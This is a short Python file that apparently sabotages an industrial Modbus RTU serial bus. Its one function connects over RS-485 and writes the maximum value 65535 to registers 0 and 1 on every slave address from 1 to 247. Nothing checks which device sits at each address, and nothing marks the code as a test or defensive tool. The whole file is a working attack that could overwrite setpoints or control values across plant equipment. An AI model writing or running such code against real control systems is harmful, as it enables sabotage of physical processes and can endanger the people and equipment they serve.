from pymodbus.client import ModbusSerialClient


def flood_rs485_bus():
    client = ModbusSerialClient(method="rtu", port="/dev/ttyUSB0", baudrate=9600)
    client.connect()
    for slave_id in range(1, 248):
        client.write_registers(0, [65535, 65535], slave=slave_id)
    client.close()
